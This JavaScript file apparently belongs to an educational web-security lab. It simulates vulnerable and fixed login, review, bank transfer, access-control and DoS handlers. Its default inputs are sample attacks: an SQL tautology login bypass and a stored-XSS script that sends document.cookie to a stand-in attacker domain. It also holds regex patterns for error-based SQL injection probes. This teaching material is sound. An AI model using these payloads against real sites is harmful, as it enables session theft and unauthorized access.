/* ============================================================================
   engine/simBackend.js — simulates the "PHP" request handlers for each
   vulnerability, in BOTH the vulnerable and the secured variant. Which variant
   runs is decided by the set of applied fixes.

   These functions DO NOT execute PHP. They reproduce the *behaviour* the thesis'
   PHP/SQL would have, so the data-flow engine can show a faithful outcome. Each
   returns a structured result; the per-vuln buildFlow() turns it into flow steps
   (pulling Czech annotations from content.cs.js).
   ========================================================================== */
var SecurityLab = (window.SecurityLab = window.SecurityLab || {});

(function (SL) {
  'use strict';
  var DB = SL.db;

  function has(fixes, id) {
    if (!fixes) return false;
    if (fixes.indexOf) return fixes.indexOf(id) !== -1;
    return !!fixes[id];
  }

  var backend = {};

  /* -------------------------------------------------------------------------
     1) SQL INJECTION — login bypass via tautology  ' OR 1=1 --
     fixes: validate, prepared, stored, leastpriv
     ------------------------------------------------------------------------- */
  backend.sqliLogin = function (input, fixes) {
    var user = input.username != null ? input.username : "' OR 1=1 --";
    var pass = input.password != null ? input.password : 'x';

    var structural = has(fixes, 'prepared') || has(fixes, 'stored');
    var validated = has(fixes, 'validate');
    var leastPriv = has(fixes, 'leastpriv');
    var verbose = !has(fixes, 'errors'); // verbose errors leak unless the fix is on

    var hasMeta = /['";]/.test(user) || user.indexOf('--') !== -1;
    var errorProbe = /extractvalue|updatexml|version\s*\(|@@version|convert\s*\(/i.test(user);
    var dropProbe = /drop\s+table/i.test(user);

    // Does the injection actually alter the query structure (reach the DB as code)?
    var injectionWorks = hasMeta && !structural && !validated;
    var canDrop = injectionWorks && !leastPriv;

    var assembled = "SELECT * FROM users WHERE username = '" + user + "' AND password = '" + pass + "'";
    var template = "SELECT id, username, password_hash, role FROM users WHERE username = :username AND is_active = 1";

    var res = {
      input: { username: user, password: pass },
      tainted: user,
      assembledQuery: assembled,
      templateQuery: template,
      structural: structural,
      validated: validated,
      injectionWorks: injectionWorks,
      canDrop: canDrop,
      leastPriv: leastPriv,
      verbose: verbose,
      errorProbe: errorProbe,
      dropProbe: dropProbe,
      neutralizedAt: null,        // 'backend' | 'database'
      neutralizingFix: null,
      success: false,
      legit: false,
      invalidCreds: false,
      sqlError: false,
      asRole: null
    };

    // --- LEGITIMATE login (no injection metacharacters) ------------------
    if (!hasMeta) {
      res.injectionWorks = false; res.canDrop = false;
      var dbUser = DB.findUserByUsername(user);
      if (dbUser && dbUser.password === pass) {
        res.success = true; res.legit = true; res.asUser = dbUser; res.asRole = dbUser.role; res.matchedRow = dbUser;
      } else {
        res.invalidCreds = true;
      }
      return res;
    }

    // --- INJECTION blocked by a structural fix ---------------------------
    if (structural) {
      res.neutralizedAt = 'database';
      res.neutralizingFix = has(fixes, 'prepared') ? 'prepared' : 'stored';
      res.boundValue = user;
      res.matchedRow = DB.findUserByUsername(user);
      return res;
    }
    if (validated) {
      res.neutralizedAt = 'backend';
      res.neutralizingFix = 'validate';
      return res;
    }

    // --- INJECTION works (concatenation, no validation) ------------------
    if (errorProbe) {
      // error-based injection: the malformed query raises a DB error
      res.sqlError = true;
      res.leakInfo = {
        dbms: 'MySQL 8.0.32',
        table: 'users',
        message: "XPATH syntax error: '~8.0.32-MySQL'",
        query: assembled
      };
      return res;
    }
    // tautology bypass → logs in as the first row (admin)
    res.success = true;
    res.matchedRow = DB.state.users[0];
    res.asRole = 'admin';
    return res;
  };

  /* -------------------------------------------------------------------------
     2) STORED XSS — review steals admin session cookie via injected <script>
     fixes: sanitize, encode, csp, httponly
     ------------------------------------------------------------------------- */
  backend.xssReview = function (input, fixes) {
    var payload = input.comment != null ? input.comment :
      'Skvělý produkt!\n<script>new Image().src="https://utocnik.cz/log?c="+document.cookie</script>';

    // Payload type: benign text, cookie-stealer, or another XSS (defacement/phishing).
    var type = input.type || (
      /[<>]|on\w+\s*=/.test(payload)
        ? (/document\.cookie/.test(payload) ? 'cookie' : 'deface')
        : 'benign');

    var sanitize = has(fixes, 'sanitize'); // strip_tags on input
    var encode = has(fixes, 'encode');     // htmlspecialchars on output (primary)
    var csp = has(fixes, 'csp');           // CSP blocks inline script
    var httponly = has(fixes, 'httponly'); // HttpOnly → cookie not readable from JS

    // strip_tags removes tags AND on*= handlers
    var stored = sanitize
      ? payload.replace(/<\/?[^>]*>/g, '').replace(/on\w+\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, '')
      : payload;

    // Client-side rendering sink: 'unsafe' (innerHTML/document.write/eval) vs
    // 'safe' (textContent). Default unsafe (the vulnerable choice).
    var domSafe = input.clientDomApi === 'safe';

    var hasCode = type !== 'benign';
    // The injected code executes only if it reaches the browser AS CODE and is
    // rendered dangerously and CSP doesn't block it. Any one layer stops it:
    //   sanitize (removed at input) · encode (escaped output) · safe DOM API · CSP.
    var executes = hasCode && !sanitize && !encode && !csp && !domSafe;
    var cookieReadable = !httponly;                 // HttpOnly hides the session cookie
    var cookieStolen = type === 'cookie' && executes && cookieReadable;
    var defaced = type === 'deface' && executes;

    // Which layer STOPPED execution (order = primary first)
    var neutralizingFix = null, neutralizedAt = null;
    if (encode) { neutralizingFix = 'encode'; neutralizedAt = 'response'; }
    else if (sanitize) { neutralizingFix = 'sanitize'; neutralizedAt = 'backend'; }
    else if (csp) { neutralizingFix = 'csp'; neutralizedAt = 'response'; }
    else if (domSafe) { neutralizingFix = 'safeDom'; neutralizedAt = 'client'; }

    return {
      payload: payload, type: type, stored: stored, tainted: payload,
      sanitize: sanitize, encode: encode, csp: csp, httponly: httponly, domSafe: domSafe,
      executes: executes, cookieReadable: cookieReadable,
      cookieStolen: cookieStolen, defaced: defaced, harmful: executes,
      adminCookie: DB.state.session.cookie,
      neutralizingFix: neutralizingFix, neutralizedAt: neutralizedAt,
      success: cookieStolen || defaced
    };
  };

  /* -------------------------------------------------------------------------
     3) CSRF — forged bank transfer / e-mail change from evil.cz
     fixes: token, samesite, origin, httpmethod
     ------------------------------------------------------------------------- */
  backend.csrfTransfer = function (input, fixes) {
    var mode = input.mode || 'get';          // 'get' | 'post' | 'legit'
    var legit = mode === 'legit';
    var method = mode === 'get' ? 'GET' : 'POST';
    var to = legit ? 'kamarad' : 'utocnik';
    var amount = legit ? 1500 : 100000;

    var token = has(fixes, 'token');
    var samesite = has(fixes, 'samesite');
    var origin = has(fixes, 'origin');
    var httpmethod = has(fixes, 'httpmethod');

    // Only the genuine bank page (same origin) carries a valid token; the browser
    // withholds the cookie cross-site under SameSite=Strict.
    var originHost = legit ? 'bank.com' : 'utocnik.cz';
    var hasValidToken = legit;
    var cookieSent = legit ? true : !samesite;
    var originOk = originHost === 'bank.com';

    var blockedBy = null, blockedAt = null;
    if (!cookieSent) { blockedBy = 'samesite'; blockedAt = 'request'; }
    else if (httpmethod && method === 'GET') { blockedBy = 'httpmethod'; blockedAt = 'backend'; }
    else if (origin && !originOk) { blockedBy = 'origin'; blockedAt = 'backend'; }
    else if (token && !hasValidToken) { blockedBy = 'token'; blockedAt = 'backend'; }

    var success = !blockedBy;

    return {
      mode: mode, legit: legit, method: method, to: to, amount: amount,
      token: token, samesite: samesite, origin: origin, httpmethod: httpmethod,
      cookieSent: cookieSent, cookie: DB.state.session.cookie,
      originHost: originHost, hasValidToken: hasValidToken,
      blockedBy: blockedBy, blockedAt: blockedAt, success: success,
      newBalanceVictim: success ? (DB.account('jan.novak').balance - amount) : DB.account('jan.novak').balance
    };
  };

  /* -------------------------------------------------------------------------
     4) BAC / IDOR — horizontal (read other user) & vertical (force-browse admin)
     fixes: ownership, uuid, leastprivApp
     ------------------------------------------------------------------------- */
  backend.idorAccess = function (input, fixes) {
    // mode: 'legit' | 'horizontal' | 'vertical' | 'enumerate' | 'api'
    var mode = input.mode || input.scenario || 'horizontal';

    var ownership = has(fixes, 'ownership');
    var uuid = has(fixes, 'uuid');
    var leastprivApp = has(fixes, 'leastprivApp');

    var sessionUserId = DB.state.session.user_id; // 1024 (jan.novak, customer)
    var targetId = input.targetId != null ? input.targetId : 1025;

    var blockedBy = null, blockedAt = null, success = false, data = null, harvested = null;

    if (mode === 'legit') {
      success = true; data = DB.findUserByUserId(sessionUserId);
    } else if (mode === 'horizontal') {
      // guessing a neighbour's id: stopped by ownership (real) or UUID (can't guess)
      if (ownership) { blockedBy = 'ownership'; blockedAt = 'database'; }
      else if (uuid) { blockedBy = 'uuid'; blockedAt = 'backend'; }
      else { success = true; data = DB.findUserByUserId(targetId); }
    } else if (mode === 'api') {
      // targeted request with a KNOWN id (e.g. leaked link): only ownership stops it
      if (ownership) { blockedBy = 'ownership'; blockedAt = 'database'; }
      else { success = true; data = DB.findUserByUserId(targetId); }
    } else if (mode === 'leaked') {
      // attacker OBTAINED a valid UUID (shared link, Referer, cache, logs). A UUID
      // is unguessable but NOT secret → UUID alone does nothing here; only the
      // ownership check stops it. (Demonstrates "security through obscurity".)
      if (ownership) { blockedBy = 'ownership'; blockedAt = 'database'; }
      else { success = true; data = DB.findUserByUserId(targetId); }
    } else if (mode === 'enumerate') {
      if (ownership) { blockedBy = 'ownership'; blockedAt = 'database'; }
      else if (uuid) { blockedBy = 'uuid'; blockedAt = 'backend'; }
      else { success = true; harvested = DB.state.users.slice(); }
    } else { // vertical — admin action (force browsing)
      if (leastprivApp) { blockedBy = 'leastprivApp'; blockedAt = 'backend'; }
      else if (ownership) { blockedBy = 'ownership'; blockedAt = 'backend'; }
      else { success = true; data = DB.findUserByUserId(targetId); }
    }

    return {
      mode: mode, scenario: mode, targetId: targetId, sessionUserId: sessionUserId,
      ownership: ownership, uuid: uuid, leastprivApp: leastprivApp, uuidActive: uuid,
      blockedBy: blockedBy, blockedAt: blockedAt, success: success,
      data: data, harvested: harvested
    };
  };

  /* -------------------------------------------------------------------------
     5) DoS — Slowloris (low & slow) & asymmetric resource exhaustion
     fixes: inputlimit, ratelimit, pagination, timeout
     ------------------------------------------------------------------------- */
  backend.dosRequest = function (input, fixes) {
    // mode: 'legit' | 'asymmetric' | 'flood' | 'largebody' | 'slowloris'
    var mode = input.type || input.mode || 'asymmetric';

    var inputlimit = has(fixes, 'inputlimit');
    var ratelimit = has(fixes, 'ratelimit');
    var pagination = has(fixes, 'pagination');
    var timeout = has(fixes, 'timeout');

    var requested = input.limit != null ? Math.max(0, Math.floor(Number(input.limit) || 0)) : 999999;
    var heavy = requested > 1000;

    var blockedBy = null, blockedAt = null, success = false, mitigated = false;
    var rowsTouched = null, effectiveLimit = null;

    if (mode === 'legit') {
      effectiveLimit = Math.min(requested, 50); rowsTouched = Math.min(effectiveLimit, 20);
    } else if (mode === 'asymmetric') {
      if (pagination) { effectiveLimit = Math.min(requested, 50); if (heavy) { blockedBy = 'pagination'; blockedAt = 'database'; } }
      else if (inputlimit && heavy) { effectiveLimit = 0; blockedBy = 'inputlimit'; blockedAt = 'backend'; }
      else if (timeout && heavy) { effectiveLimit = requested; mitigated = true; blockedBy = 'timeout'; blockedAt = 'backend'; }
      else { effectiveLimit = requested; }
      rowsTouched = Math.min(effectiveLimit, DB.state.productCount);
      success = !blockedBy && heavy && rowsTouched > 100000;
    } else if (mode === 'flood') {
      if (ratelimit) { blockedBy = 'ratelimit'; blockedAt = 'backend'; }
      success = !blockedBy;
    } else if (mode === 'largebody') {
      if (inputlimit) { blockedBy = 'inputlimit'; blockedAt = 'backend'; }
      success = !blockedBy;
    } else { // slowloris
      if (timeout) { blockedBy = 'timeout'; blockedAt = 'backend'; }
      else if (ratelimit) { blockedBy = 'ratelimit'; blockedAt = 'request'; }
      success = !blockedBy;
    }

    // resource meters (0..100) for the final/critical state — driven by the outcome
    var meters;
    if (mode === 'legit') meters = { cpu: 11, mem: 14, pool: 9, latency: 55 };
    else if (success) meters = mode === 'slowloris' ? { cpu: 22, mem: 34, pool: 100, latency: 45000 }
      : mode === 'largebody' ? { cpu: 58, mem: 100, pool: 60, latency: 20000 }
      : mode === 'flood' ? { cpu: 98, mem: 72, pool: 96, latency: 30000 }
      : { cpu: 100, mem: 97, pool: 100, latency: 60000 }; // asymmetric
    else if (mitigated) meters = { cpu: 62, mem: 48, pool: 55, latency: 3000 };
    else meters = { cpu: 9, mem: 12, pool: 8, latency: 45 };

    return {
      mode: mode, type: mode, requested: requested, heavy: heavy,
      blockedBy: blockedBy, blockedAt: blockedAt, success: success, mitigated: mitigated,
      rowsTouched: rowsTouched, effectiveLimit: effectiveLimit,
      totalRows: DB.state.productCount, meters: meters
    };
  };

  SL.backend = backend;
  SL.backend.has = has;
})(SecurityLab);
